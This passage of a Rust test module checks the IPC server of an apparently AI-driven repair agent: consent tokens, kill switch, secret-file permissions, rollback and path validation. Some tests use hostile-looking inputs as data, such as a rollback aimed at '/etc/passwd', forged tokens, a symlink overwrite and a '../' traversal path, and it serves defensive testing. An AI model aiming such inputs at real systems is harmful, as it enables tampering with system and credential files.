      std::fs::write(tmp.path().join("mods").join(format!("m{n}.jar")), [n; 4]).unwrap();
      let root = tmp.path().display().to_string();
      let mut b = FileBackup::new(&root, &NativeFileSystem).unwrap();
      b.backup_tree(&root, &NativeFileSystem, u64::MAX).unwrap();
      (tmp, b)
    };
    let (_a, ba) = mk(1);
    let (b, bb) = mk(2);
    let snap = "com.apple.TimeMachine.2026-10-17-081203.local";
    let ha = crate::fix::file_undo::register(base.path(), &ba, Some(snap)).unwrap();
    let hb = crate::fix::file_undo::register(base.path(), &bb, Some(snap)).unwrap();
    assert_ne!(ha, hb);
    assert_eq!(undo_snapshot_id(base.path(), &ha), snap);
    assert_eq!(
      undo_snapshot_id(base.path(), &hb),
      snap,
      "must try the recorded snapshot, not the handle"
    );
    assert_eq!(undo_snapshot_id(base.path(), "no-record"), "no-record");

    std::fs::remove_file(b.path().join("mods").join("m2.jar")).unwrap();
    let tried = std::sync::Mutex::new(None::<String>);
    let id = undo_snapshot_id(base.path(), &hb);
    let report = crate::fix::file_undo::manual_undo(base.path(), &hb, true, || async {
      *tried.lock().unwrap() = Some(id.clone());
      Err("mounting APFS snapshot requires root".to_string())
    })
    .await
    .unwrap();
    assert_eq!(tried.lock().unwrap().as_deref(), Some(snap));
    assert!(
      matches!(
        report.method,
        crate::fix::file_undo::UndoMethod::FileBackup(_)
      ),
      "{report:?}"
    );
    assert!(
      b.path().join("mods").join("m2.jar").exists(),
      "file backup fallback did not restore B"
    );
  }

  #[test]
  fn steam_diagnose_understands_a_users_sentence() {
    // The exact question this exists to answer. An unparsed symptom would send
    // the diagnosis down the wrong branch, so this is the entry point's gate.
    let params = serde_json::json!({ "symptom": "why won't my steam game start" });
    let resp = handle_steam_diagnose(Some(&params), serde_json::json!(1));
    let body = serde_json::to_value(&resp).unwrap();
    assert!(
      body.get("error").is_none(),
      "should have parsed the symptom, got {body}"
    );
  }

  #[test]
  fn steam_diagnose_refuses_rather_than_guessing() {
    // Saying "I don't understand" beats picking a symptom at random.
    let params = serde_json::json!({ "symptom": "my keyboard is sticky" });
    let resp = handle_steam_diagnose(Some(&params), serde_json::json!(1));
    let body = serde_json::to_value(&resp).unwrap();
    let err = body.get("error").expect("must be an error");
    let msg = err.get("message").and_then(|m| m.as_str()).unwrap_or("");
    assert!(
      msg.contains("won't start"),
      "error must show valid phrasings: {msg}"
    );
  }

  #[test]
  fn steam_scan_on_a_machine_without_steam_is_not_an_error() {
    // CI has no Steam install; an empty result must be success, not failure.
    let resp = handle_steam_scan(Some(&serde_json::json!({"top": 5})), serde_json::json!(1));
    let body = serde_json::to_value(&resp).unwrap();
    assert!(
      body.get("error").is_none(),
      "empty scan must succeed: {body}"
    );
  }

  use super::*;

  #[test]
  fn test_validate_ipc_auth_no_secret_configured() {
    // When no secret is stored in OnceLock, auth should pass (startup race)
    // IPC_SECRET is a static — can't easily reset between tests.
    // We test the function logic directly instead.
    assert!(validate_ipc_auth_inner(None, None));
  }

  #[test]
  fn test_validate_ipc_auth_valid() {
    let secret = "abc123deadbeef";
    let params = serde_json::json!({"__ipc_secret": "abc123deadbeef"});
    assert!(validate_ipc_auth_inner(Some(secret), Some(&params)));
  }

  #[test]
  fn test_validate_ipc_auth_invalid() {
    let secret = "abc123deadbeef";
    let params = serde_json::json!({"__ipc_secret": "wrong_secret!!"});
    assert!(!validate_ipc_auth_inner(Some(secret), Some(&params)));
  }

  #[test]
  fn test_validate_ipc_auth_missing_field() {
    let secret = "abc123deadbeef";
    let params = serde_json::json!({"method": "health"});
    assert!(!validate_ipc_auth_inner(Some(secret), Some(&params)));
  }

  #[test]
  fn test_validate_ipc_auth_no_params() {
    let secret = "abc123deadbeef";
    assert!(!validate_ipc_auth_inner(Some(secret), None));
  }

  #[test]
  fn test_validate_ipc_auth_length_mismatch() {
    let secret = "abc123deadbeef";
    let params = serde_json::json!({"__ipc_secret": "short"});
    assert!(!validate_ipc_auth_inner(Some(secret), Some(&params)));
  }

  #[test]
  fn test_ipc_secret_path() {
    let socket = PathBuf::from("/home/user/.justfixit/agent.sock");
    assert_eq!(
      ipc_secret_path(&socket),
      PathBuf::from("/home/user/.justfixit/agent.secret")
    );
  }

  #[test]
  fn test_write_and_read_secret() {
    let dir = tempfile::TempDir::new().unwrap();
    let socket_path = dir.path().join("agent.sock");
    let secret = "test_secret_hex_value";
    write_secret_file(&socket_path, secret).unwrap();

    let secret_path = ipc_secret_path(&socket_path);
    let read_back = std::fs::read_to_string(secret_path).unwrap();
    assert_eq!(read_back, secret);

    #[cfg(unix)]
    {
      use std::os::unix::fs::PermissionsExt;
      let meta = std::fs::metadata(ipc_secret_path(&socket_path)).unwrap();
      assert_eq!(meta.permissions().mode() & 0o777, 0o600);
    }
  }

  /// Testable version of validate_ipc_auth that doesn't depend on static OnceLock.
  fn validate_ipc_auth_inner(secret: Option<&str>, params: Option<&serde_json::Value>) -> bool {
    let Some(secret) = secret else {
      return true;
    };
    let Some(params) = params else {
      return false;
    };
    let Some(token) = params.get("__ipc_secret").and_then(|v| v.as_str()) else {
      return false;
    };
    use subtle::ConstantTimeEq;
    token.as_bytes().ct_eq(secret.as_bytes()).into()
  }

  // ----- Compile-time guard: ensure run_sh() is never reintroduced -----

  #[test]
  fn no_shell_interpolation_calls_exist() {
    let src = include_str!("ipc_server.rs");
    // Build the banned pattern dynamically so this test doesn't trigger itself.
    // We're looking for: fn run_sh( or run_sh( as a call site.
    let banned = ["run", "_sh("].concat();
    let mut violations = Vec::new();
    for (i, line) in src.lines().enumerate() {
      let trimmed = line.trim();
      if trimmed.starts_with("//") || trimmed.starts_with("///") || trimmed.starts_with('*') {
        continue;
      }
      // Skip lines inside this test (the concat construction above)
      if trimmed.contains(".concat()") || trimmed.contains("violations") {
        continue;
      }
      if trimmed.contains(&banned) {
        violations.push(format!("  line {}: {trimmed}", i + 1));
      }
    }
    assert!(
      violations.is_empty(),
      "Shell interpolation via sh -c is banned. Route commands through the gated argv executor instead.\nViolations:\n{}",
      violations.join("\n")
    );
  }

  // ── Minecraft gate refusal tests (T-29-13, T-29-14) ─────────────────────

  #[test]
  fn scope_minecraft_report_to_problem_id_narrows_to_consented_issue_and_fails_closed() {
    use justfixit_minecraft_core::{
      DiagnosticIssue, DiagnosticReport, IssueCategory, IssueSeverity, RepairSuggestion,
    };

    let issue_oom = DiagnosticIssue {
      severity: IssueSeverity::Critical,
      category: IssueCategory::OutOfMemory,
      description: "Heap too small".to_string(),
      affected_mods: vec![],
    };
    let issue_dep_a = DiagnosticIssue {
      severity: IssueSeverity::Warning,
      category: IssueCategory::MissingDependency,
      description: "Missing fabric-api for sodium".to_string(),
      affected_mods: vec!["sodium".to_string(), "fabric-api".to_string()],
    };
    let issue_dep_b = DiagnosticIssue {
      severity: IssueSeverity::Warning,
      category: IssueCategory::MissingDependency,
      description: "Missing architectury for cobblemon".to_string(),
      affected_mods: vec!["cobblemon".to_string()],
    };

    let id_oom = minecraft_issue_id(&issue_oom);
    let id_dep_a = minecraft_issue_id(&issue_dep_a);
    let id_dep_b = minecraft_issue_id(&issue_dep_b);
    assert!(id_dep_a.starts_with("minecraft-missing_dependency-"));
    assert_eq!(
      id_dep_a.len(),
      "minecraft-missing_dependency-".len() + 12,
      "content hash suffix must be 12 hex chars: {id_dep_a}"
    );
    assert_ne!(
      id_dep_a, id_dep_b,
      "two distinct issues in the same category must produce distinct content-hashed IDs"
    );

    // Affected mods order & description whitespace normalization must not change ID
    let mut issue_dep_a_reordered = issue_dep_a.clone();
    issue_dep_a_reordered.affected_mods.reverse();
    issue_dep_a_reordered.description = "  Missing   fabric-api   for sodium ".to_string();
    assert_eq!(minecraft_issue_id(&issue_dep_a_reordered), id_dep_a);

    let base_report = DiagnosticReport {
      instance_path: "/tmp/mc".to_string(),
      minecraft_version: Some("1.21.1".to_string()),
      loader_type: Some("fabric".to_string()),
      issues: vec![issue_oom.clone(), issue_dep_a.clone(), issue_dep_b.clone()],
      suggestions: vec![
        RepairSuggestion {
          priority: 1,
          description: "Increase JVM memory".to_string(),
          automated: true,
          category: IssueCategory::OutOfMemory,
        },
        RepairSuggestion {
          priority: 2,
          description: "Install missing dependencies".to_string(),
          automated: true,
          category: IssueCategory::MissingDependency,
        },
      ],
      crash_reports_analyzed: 1,
      mods_scanned: 3,
    };

    // Omitted problem_id keeps full report for backward-compatible callers
    let full = scope_minecraft_report_to_problem_id(base_report.clone(), None).unwrap();
    assert_eq!(full.issues.len(), 3);
    assert!(!effective_minecraft_skip_deps(false, None, &full));

    // Reversing scan order MUST STILL target the exact consented same-category issue!
    let mut reversed_report = base_report.clone();
    reversed_report.issues.reverse();
    let scoped_dep_b =
      scope_minecraft_report_to_problem_id(reversed_report, Some(&id_dep_b)).unwrap();
    assert_eq!(scoped_dep_b.issues.len(), 1);
    assert_eq!(
      scoped_dep_b.issues[0].description,
      "Missing architectury for cobblemon"
    );
    assert_eq!(scoped_dep_b.suggestions.len(), 1);
    assert_eq!(
      scoped_dep_b.suggestions[0].category,
      IssueCategory::MissingDependency
    );
    assert!(!effective_minecraft_skip_deps(
      false,
      Some(&id_dep_b),
      &scoped_dep_b
    ));

    // Scoping to OutOfMemory narrows suggestions and enables effective_skip_deps
    let scoped_oom =
      scope_minecraft_report_to_problem_id(base_report.clone(), Some(&id_oom)).unwrap();
    assert_eq!(scoped_oom.issues.len(), 1);
    assert_eq!(scoped_oom.issues[0].category, IssueCategory::OutOfMemory);
    assert_eq!(scoped_oom.suggestions.len(), 1);
    assert_eq!(
      scoped_oom.suggestions[0].category,
      IssueCategory::OutOfMemory
    );
    assert!(effective_minecraft_skip_deps(
      false,
      Some(&id_oom),
      &scoped_oom
    ));

    // Empty / whitespace / unknown problem_id MUST fail closed
    assert!(scope_minecraft_report_to_problem_id(base_report.clone(), Some("")).is_err());
    assert!(scope_minecraft_report_to_problem_id(base_report.clone(), Some("   ")).is_err());
    let err =
      scope_minecraft_report_to_problem_id(base_report, Some("minecraft-nonexistent-deadbeef0000"))
        .unwrap_err();
    assert!(err.contains("unknown Minecraft problem_id"));
  }

  /// QA 0.1.3 blocker 3c: after restore, what the fix created must go, the
  /// originals and the retained backup session must stay, and a symlink to
  /// outside the instance is removed as a link without touching its target.
  #[cfg(unix)]
  #[test]
  fn rollback_cleanup_removes_fix_artifacts_only() {
    use justfixit_minecraft_core::file_backup::FileBackup;
    use justfixit_minecraft_native::NativeFileSystem;
    let tmp = tempfile::TempDir::new().unwrap();
    let outside = tempfile::TempDir::new().unwrap();
    std::fs::write(outside.path().join("keep.txt"), b"keep").unwrap();
    let root = tmp.path().display().to_string();
    std::fs::create_dir_all(format!("{root}/mods")).unwrap();
    std::fs::write(format!("{root}/mods/create.jar"), b"jar").unwrap();
    std::fs::write(format!("{root}/launcher_profiles.json"), b"{}").unwrap();

    let fs = NativeFileSystem;
    let mut b = FileBackup::new(&root, &fs).unwrap();
    b.backup_tree(&root, &fs, u64::MAX).unwrap();

    std::fs::create_dir_all(format!("{root}/mods.backup")).unwrap();
    std::fs::write(format!("{root}/mods.backup/create.jar"), b"jar").unwrap();
    std::fs::write(format!("{root}/launcher_profiles.json.backup"), b"{}").unwrap();
    std::os::unix::fs::symlink(outside.path(), format!("{root}/linked-out")).unwrap();
    std::fs::remove_file(format!("{root}/mods/create.jar")).unwrap();

    b.restore_all(&fs).unwrap();
    let created = b.paths_created_since_backup(&fs).unwrap();
    let (removed, failures) = crate::fix::file_undo::remove_created_paths(&created);
    assert!(failures.is_empty(), "{failures:?}");
    assert_eq!(removed, 3);
    assert_eq!(
      std::fs::read(format!("{root}/mods/create.jar")).unwrap(),
      b"jar"
    );
    assert!(std::path::Path::new(&format!("{root}/launcher_profiles.json")).exists());
    assert!(!std::path::Path::new(&format!("{root}/mods.backup")).exists());
    assert!(!std::path::Path::new(&format!("{root}/launcher_profiles.json.backup")).exists());
    assert!(std::fs::symlink_metadata(format!("{root}/linked-out")).is_err());
    assert!(
      outside.path().join("keep.txt").exists(),
      "symlink target must survive"
    );
    assert!(
      std::path::Path::new(b.backup_dir()).exists(),
      "backup session is retained"
    );
  }

  /// Proves that `handle_minecraft_apply_fix` refuses an empty consent token
  /// (T-29-13: ConsentGate blocks before any side effect).
  #[tokio::test]
  async fn minecraft_apply_fix_refuses_missing_consent_token() {
    let params = serde_json::json!({ "dry_run": true });
    let id = serde_json::json!(1);
    let resp = handle_minecraft_apply_fix(Some(&params), id).await;
    // Must be an error, not success.
    assert!(
      resp.error.is_some(),
      "expected error for missing consent_token"
    );
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("consent_token"),
      "error message should mention consent_token, got: {msg}"
    );
  }

  /// Proves that `handle_minecraft_apply_fix` refuses an explicitly empty
  /// consent token string (T-29-13).
  #[tokio::test]
  async fn minecraft_apply_fix_refuses_empty_consent_token() {
    let params = serde_json::json!({ "consent_token": "", "dry_run": true });
    let id = serde_json::json!(2);
    let resp = handle_minecraft_apply_fix(Some(&params), id).await;
    assert!(
      resp.error.is_some(),
      "expected error for empty consent_token"
    );
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("consent_token"),
      "error message should mention consent_token, got: {msg}"
    );
  }

  /// Proves that an engaged kill switch aborts a Minecraft fix (T-29-14).
  #[tokio::test]
  async fn minecraft_apply_fix_refuses_when_kill_switch_engaged() {
    let dir = tempfile::TempDir::new().unwrap();
    let kill_file = dir.path().join("KILL_SWITCH");
    std::fs::write(&kill_file, "activated: test\nreason: test kill\n").unwrap();

    // Temporarily override home_dir is not feasible; instead test ExecutionGates directly.
    // The gate check is the same code path — verify KillSwitchEngaged bubbles out.
    let ks = crate::safety::kill_switch::KillSwitch::new(dir.path());
    assert!(
      ks.is_active(),
      "kill switch should be active after writing kill file"
    );

    let gates = crate::agent::executor::ExecutionGates::new(
      Some(ks),
      crate::agent::executor::ConsentGate::token("tok".to_string(), "tok".to_string()),
    );
    let result = gates.check();
    assert!(
      result.is_err(),
      "gates.check() must fail with kill switch engaged"
    );
    match result.unwrap_err() {
      crate::agent::executor::ExecutorError::KillSwitchEngaged(_) => {}
      e => panic!("expected KillSwitchEngaged, got: {e}"),
    }
  }

  // ── discover_and_fix consent gate tests (T-32-10, T-32-11) ─────────────────

  /// Proves that `request_discover_consent` mints a server-side token keyed to
  /// `problem_id` and returns it via `dispatch_for_test` (T-32-10).
  #[tokio::test]
  async fn request_discover_consent_mints_token() {
    let params = serde_json::json!({ "problem_id": "test-prob-dc-1" });
    let id = serde_json::json!(10);
    let resp = dispatch_for_test("request_discover_consent", Some(&params), id).await;
    assert!(!resp.is_error(), "request_discover_consent should succeed");
    let token = resp
      .result_value()
      .and_then(|v| v.get("consent_token"))
      .and_then(|v| v.as_str())
      .expect("response must contain consent_token string");
    assert_eq!(
      token.len(),
      64,
      "CSPRNG token should be 64 hex chars (32 bytes)"
    );
    // Token must be stored: a subsequent discover_and_fix with a forged token
    // must be rejected while the real token was consumed here (we prove
    // rejection below in the forged-token test using a fresh problem_id).
  }

  /// Proves that `request_discover_consent` is rejected when `problem_id` is
  /// absent (INVALID_PARAMS, T-32-10).
  #[tokio::test]
  async fn request_discover_consent_requires_problem_id() {
    let params = serde_json::json!({});
    let id = serde_json::json!(11);
    let resp = dispatch_for_test("request_discover_consent", Some(&params), id).await;
    assert!(resp.is_error(), "missing problem_id must be rejected");
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
  }

  /// Security review follow-up to fc422779 (cross-kind consent-key
  /// confusion): a `problem_id` colliding with the reserved rollback
  /// consent-key namespace must be rejected outright, not stored under that
  /// key — otherwise an attacker-minted discover token would land at a key a
  /// rollback consumer looks up, breaking kind-isolation between consent
  /// types.
  #[tokio::test]
  async fn request_discover_consent_rejects_reserved_rollback_namespace() {
    let colliding_id = rollback_consent_key("attacker-snapshot", &["/etc/passwd".to_string()]);
    let params = serde_json::json!({ "problem_id": colliding_id });
    let resp = dispatch_for_test(
      "request_discover_consent",
      Some(&params),
      serde_json::json!(30),
    )
    .await;
    assert!(
      resp.is_error(),
      "problem_id in the reserved rollback namespace must be rejected"
    );
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));

    // Confirm no token was stored at the colliding key: a rollback_fix call
    // for the matching target must still report "no pending consent" rather
    // than accepting a token that originated from the discover-consent mint.
    let dir = tempfile::TempDir::new().unwrap();
    let rollback_params = serde_json::json!({
      "snapshot_name": "attacker-snapshot",
      "changed_paths": ["/etc/passwd"],
      "consent_token": "any-value-would-do-if-a-token-were-stored",
    });
    let rollback_resp =
      handle_rollback_fix_gated(Some(&rollback_params), serde_json::json!(31), dir.path()).await;
    assert!(rollback_resp.is_error());
    assert!(
      rollback_resp
        .error
        .unwrap()
        .message
        .contains("invalid or expired consent token"),
      "no discover-minted token should be able to authorize this rollback target"
    );
  }

  /// The reserved-namespace rejection is prefix-based (`__`), so it also
  /// covers the Minecraft consent slot, not just the rollback prefix.
  #[tokio::test]
  async fn request_discover_consent_rejects_minecraft_namespace() {
    let params = serde_json::json!({ "problem_id": MINECRAFT_CONSENT_KEY });
    let resp = dispatch_for_test(
      "request_discover_consent",
      Some(&params),
      serde_json::json!(32),
    )
    .await;
    assert!(
      resp.is_error(),
      "problem_id colliding with MINECRAFT_CONSENT_KEY must be rejected"
    );
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
  }

  /// Proves that `handle_discover_and_fix` rejects a forged token (T-32-11):
  /// a caller that never called `request_discover_consent` first (or supplies
  /// a wrong token) must be refused.
  #[tokio::test]
  async fn discover_and_fix_refuses_forged_token() {
    let params = serde_json::json!({
      "problem_id": "test-prob-forge-1",
      "consent_token": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      "symptoms": ["slow computer"],
      "dry_run": true,
    });
    let id = serde_json::json!(12);
    let resp = handle_discover_and_fix(Some(&params), id).await;
    assert!(resp.is_error(), "forged token must be refused");
    let msg = resp.error.unwrap().message;
    assert!(
      msg.contains("consent") || msg.contains("token"),
      "error must mention consent/token, got: {msg}"
    );
  }

  /// Proves that `handle_discover_and_fix` rejects a missing consent_token field (T-32-11).
  #[tokio::test]
  async fn discover_and_fix_refuses_missing_token() {
    let params = serde_json::json!({
      "problem_id": "test-prob-notok-1",
      "symptoms": ["slow computer"],
    });
    let id = serde_json::json!(13);
    let resp = handle_discover_and_fix(Some(&params), id).await;
    assert!(resp.is_error(), "missing consent_token must be refused");
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
  }

  /// Final-review follow-up to 7d1f3926: the reserved-namespace check landed
  /// at the discover-consent MINT site but not at the discover_and_fix
  /// CONSUMPTION site. A caller passing a reserved-namespace `problem_id`
  /// (e.g. a rollback consent key) as `problem_id` must be rejected before
  /// any `AI_CONSENT_TOKENS.remove` happens — otherwise a garbage-token probe
  /// would burn a pending internal token, and a caller who somehow knows the
  /// full internal key could redeem a rollback-minted token via discover_and_fix.
  #[tokio::test]
  async fn discover_and_fix_rejects_reserved_namespace_problem_id_before_consuming() {
    let reserved_key = rollback_consent_key("x", &["y".to_string()]);
    // Pre-mint a real pending token at that reserved key, as if a rollback
    // consent request had legitimately minted it.
    {
      let mut map = AI_CONSENT_TOKENS.lock().unwrap();
      map.insert(
        reserved_key.clone(),
        StoredConsentToken {
          token: "pending-rollback-token".to_string(),
          issued_at: Instant::now(),
          plan_digest: None,
        },
      );
    }

    let params = serde_json::json!({
      "problem_id": reserved_key,
      "consent_token": "any-garbage-value-would-do",
      "symptoms": ["slow computer"],
      "dry_run": true,
    });
    let resp = handle_discover_and_fix(Some(&params), serde_json::json!(40)).await;
    assert!(
      resp.is_error(),
      "reserved-namespace problem_id must be rejected"
    );
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));

    // The pre-minted internal token must still be present: rejection must
    // happen BEFORE map.remove, not after a failed compare.
    let map = AI_CONSENT_TOKENS.lock().unwrap();
    assert_eq!(
      map.get(&reserved_key).map(|t| t.token.as_str()),
      Some("pending-rollback-token"),
      "reserved-key token must not be consumed by a rejected discover_and_fix call"
    );
  }

  /// Final-review follow-up to 7d1f3926, mirrored for the other consumption
  /// site: `handle_approve_and_execute_fix` must also reject a reserved-
  /// namespace `problem_id` before consuming anything from
  /// `AI_CONSENT_TOKENS`.
  #[tokio::test]
  async fn approve_and_execute_fix_rejects_reserved_namespace_problem_id_before_consuming() {
    let reserved_key = rollback_consent_key("approve-x", &["approve-y".to_string()]);
    {
      let mut map = AI_CONSENT_TOKENS.lock().unwrap();
      map.insert(
        reserved_key.clone(),
        StoredConsentToken {
          token: "pending-rollback-token-2".to_string(),
          issued_at: Instant::now(),
          plan_digest: None,
        },
      );
    }

    let params = serde_json::json!({
      "problem_id": reserved_key,
      "consent_token": "any-garbage-value-would-do",
      "title": "test issue",
    });
    let resp = handle_approve_and_execute_fix(Some(&params), serde_json::json!(41)).await;
    assert!(
      resp.is_error(),
      "reserved-namespace problem_id must be rejected"
    );
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));

    let map = AI_CONSENT_TOKENS.lock().unwrap();
    assert_eq!(
      map.get(&reserved_key).map(|t| t.token.as_str()),
      Some("pending-rollback-token-2"),
      "reserved-key token must not be consumed by a rejected approve_and_execute_fix call"
    );
  }

  #[tokio::test]
  async fn discover_consent_token_cannot_authorize_approve_and_execute_fix() {
    let problem_id = "cross-method-iso-1";
    let mint_resp = dispatch_for_test(
      "request_discover_consent",
      Some(&serde_json::json!({ "problem_id": problem_id })),
      serde_json::json!(101),
    )
    .await;
    let token = mint_resp
      .result_value()
      .and_then(|v| v.get("consent_token"))
      .and_then(|v| v.as_str())
      .expect("minted discover token")
      .to_string();

    let approve_resp = handle_approve_and_execute_fix(
      Some(&serde_json::json!({
        "problem_id": problem_id,
        "consent_token": token,
        "title": "cross-method test",
      })),
      serde_json::json!(102),
    )
    .await;
    assert!(
      approve_resp.is_error(),
      "discover token must not authorize approve_and_execute_fix"
    );
    assert_eq!(approve_resp.error_code(), Some(INVALID_PARAMS));
  }

  #[tokio::test]
  async fn approve_and_execute_fix_rejects_mismatched_plan_digest() {
    let problem_id = "digest-mismatch-1";
    let token = generate_consent_token();
    store_consent_token(
      propose_consent_key(problem_id),
      token.clone(),
      Some("expected-digest-aaa".to_string()),
    )
    .unwrap();
    remember_fix_plan(
      problem_id,
      &FixPlan::NotActionable {
        reason: "different plan".to_string(),
      },
      &crate::agent::snapshot::recommend_backup_scope("other", None, "", "", false, false),
    );

    let resp = handle_approve_and_execute_fix(
      Some(&serde_json::json!({
        "problem_id": problem_id,
        "consent_token": token,
        "title": "digest mismatch test",
      })),
      serde_json::json!(103),
    )
    .await;
    assert!(resp.is_error(), "mismatched plan digest must be rejected");
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
  }

  #[tokio::test]
  async fn read_line_bounded_rejects_oversized_line() {
    let oversized = format!("{}\n", "a".repeat(128));
    let mut reader = BufReader::new(oversized.as_bytes());
    let err = read_line_bounded(&mut reader, 64).await.unwrap_err();
    assert!(err.contains("exceeds maximum line size"), "{err}");

    let ok_line = "{\"jsonrpc\":\"2.0\"}\n";
    let mut reader2 = BufReader::new(ok_line.as_bytes());
    let got = read_line_bounded(&mut reader2, 64).await.unwrap();
    assert_eq!(got.as_deref(), Some(ok_line));
  }

  #[test]
  fn validate_minecraft_instance_path_rejects_unsafe_paths() {
    assert!(validate_minecraft_instance_path("").is_err());
    assert!(validate_minecraft_instance_path("relative/path").is_err());
    assert!(validate_minecraft_instance_path("/tmp/../etc").is_err());
    assert!(validate_minecraft_instance_path("/etc").is_err());
    if let Some(home) = dirs::home_dir() {
      // Must reject $HOME itself and sensitive dot-directories under $HOME
      assert!(validate_minecraft_instance_path(&home.display().to_string()).is_err());
      let ssh = home.join(".ssh");
      if ssh.is_dir() {
        assert!(validate_minecraft_instance_path(&ssh.display().to_string()).is_err());
      }
    }
    let dir = tempfile::TempDir::new().unwrap();
    // Directory without Minecraft markers is rejected
    assert!(validate_minecraft_instance_path(&dir.path().display().to_string()).is_err());
    // Directory with a Minecraft marker (`mods`) is accepted
    std::fs::create_dir(dir.path().join("mods")).unwrap();
    assert!(validate_minecraft_instance_path(&dir.path().display().to_string()).is_ok());
  }

  #[cfg(unix)]
  #[test]
  fn write_secret_file_sets_0600_and_refuses_symlink() {
    use std::os::unix::fs::PermissionsExt;
    let dir = tempfile::TempDir::new().unwrap();
    let sock = dir.path().join("agent.sock");
    write_secret_file(&sock, "0123456789abcdef").unwrap();
    let secret_path = ipc_secret_path(&sock);
    let mode = std::fs::symlink_metadata(&secret_path)
      .unwrap()
      .permissions()
      .mode()
      & 0o777;
    assert_eq!(mode, 0o600);

    let dir2 = tempfile::TempDir::new().unwrap();
    let sock2 = dir2.path().join("agent.sock");
    let target = dir2.path().join("victim");
    std::fs::write(&target, "keep").unwrap();
    std::os::unix::fs::symlink(&target, ipc_secret_path(&sock2)).unwrap();
    assert!(write_secret_file(&sock2, "overwrite").is_err());
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "keep");
  }

  /// Proves the mint→consume round-trip: after `request_discover_consent` stores
  /// a token, the same token is accepted by `handle_discover_and_fix` (the call
  /// proceeds past the consent gate AND past trust-anchor resolution — the
  /// compiled-in default anchor now always resolves, pick-list #6 — then fails
  /// deterministically at the symptoms check, which sits after both gates).
  /// A replay of the consumed token must then be refused (single-use).
  #[tokio::test]
  async fn discover_and_fix_accepts_server_minted_token() {
    let problem_id = "test-prob-roundtrip-1";
    // Step 1: mint a server-side token.
    let mint_params = serde_json::json!({ "problem_id": problem_id });
    let mint_resp = dispatch_for_test(
      "request_discover_consent",
      Some(&mint_params),
      serde_json::json!(20),
    )
    .await;
    assert!(!mint_resp.is_error(), "mint must succeed");
    let token = mint_resp
      .result_value()
      .and_then(|v| v.get("consent_token"))
      .and_then(|v| v.as_str())
      .expect("mint response must have consent_token")
      .to_string();

    // Step 2: pass the minted token to discover_and_fix WITHOUT symptoms.
    // The call must clear the consent gate, resolve the trust anchor (the
    // compiled-in default guarantees resolution even with no env var), and
    // then fail at the symptoms requirement — the first check downstream of
    // both gates. This keeps the test deterministic (no routing/cache).
    let isolated_audit = tempfile::TempDir::new().unwrap();
    let fix_params = serde_json::json!({
      "problem_id": problem_id,
      "consent_token": token,
      "dry_run": true,
    });
    let fix_resp = handle_discover_and_fix_in(
      Some(&fix_params),
      serde_json::json!(21),
      Some(isolated_audit.path()),
    )
    .await;
    assert!(
      fix_resp.is_error(),
      "discover_and_fix should error (no symptoms given)"
    );
    let msg = fix_resp.error.unwrap().message;
    assert!(
      !msg.contains("invalid or expired consent token"),
      "should have passed the consent gate; got: {msg}"
    );
    assert!(
      !msg.contains("no trusted public key configured"),
      "compiled-in default trust anchor must resolve with no env var; got: {msg}"
    );
    assert!(
      msg.contains("symptoms"),
      "should fail at the symptoms check (past consent + trust gates); got: {msg}"
    );

    // Step 3: replay the consumed token — must be refused (single-use).
    let replay_params = serde_json::json!({
      "problem_id": problem_id,
      "consent_token": token,
      "symptoms": ["test symptom"],
      "dry_run": true,
    });
    let replay_resp = handle_discover_and_fix_in(
      Some(&replay_params),
      serde_json::json!(22),
      Some(isolated_audit.path()),
    )
    .await;
    assert!(replay_resp.is_error(), "replayed token must be refused");
    let replay_msg = replay_resp.error.unwrap().message;
    assert!(
      replay_msg.contains("invalid or expired consent token"),
      "consumed token must not be reusable; got: {replay_msg}"
    );
  }

  // ── rollback_fix consent + kill-switch gate tests (pick-list #7,
  //    docs/plans/2026-07-02-gate-rollback-fix-ipc.md) ─────────────────────

  /// Mint a rollback consent token for `snapshot_name` + `changed_paths`
  /// through the real dispatch path and return it.
  async fn mint_rollback_token(snapshot_name: &str, changed_paths: &[&str]) -> String {
    let params = serde_json::json!({
      "snapshot_name": snapshot_name,
      "changed_paths": changed_paths,
    });
    let resp = dispatch_for_test(
      "request_rollback_consent",
      Some(&params),
      serde_json::json!(0),
    )
    .await;
    assert!(!resp.is_error(), "request_rollback_consent must succeed");
    resp
      .result_value()
      .and_then(|v| v.get("consent_token"))
      .and_then(|v| v.as_str())
      .expect("mint response must contain consent_token")
      .to_string()
  }

  /// Proves `request_rollback_consent` mints a CSPRNG token and rejects a
  /// missing snapshot_name (target binding is mandatory at mint time).
  #[tokio::test]
  async fn request_rollback_consent_mints_token_and_requires_snapshot_name() {
    let token = mint_rollback_token("test-rb-mint-1", &[]).await;
    assert_eq!(
      token.len(),
      64,
      "CSPRNG token should be 64 hex chars (32 bytes)"
    );

    let resp = dispatch_for_test(
      "request_rollback_consent",
      Some(&serde_json::json!({})),
      serde_json::json!(1),
    )
    .await;
    assert!(resp.is_error(), "missing snapshot_name must be rejected");
    assert_eq!(resp.error_code(), Some(INVALID_PARAMS));
  }

  /// QA 0.1.3 (CI pipeline 2909545589): manual Undo through the real IPC
  /// handler, gates included, for a Minecraft fix with no usable system
  /// snapshot. It restores from the file backup and removes the leftovers.
  #[tokio::test]
  async fn rollback_fix_ipc_falls_back_to_the_file_backup() {
    use justfixit_minecraft_core::file_backup::FileBackup;
    use justfixit_minecraft_native::NativeFileSystem;
    let base = tempfile::TempDir::new().unwrap();
    let inst = tempfile::TempDir::new().unwrap();
    let root = inst.path().display().to_string();
    std::fs::create_dir_all(inst.path().join("mods")).unwrap();
    std::fs::write(inst.path().join("mods").join("create.jar"), b"jar").unwrap();
    std::fs::write(inst.path().join("launcher_profiles.json"), b"{}").unwrap();
    let fs = NativeFileSystem;
    let mut b = FileBackup::new(&root, &fs).unwrap();
    b.backup_tree(&root, &fs, u64::MAX).unwrap();
    let handle = crate::fix::file_undo::register(base.path(), &b, None).unwrap();

    std::fs::rename(
      inst.path().join("mods"),
      inst.path().join("mods.jfx-safe-mode"),
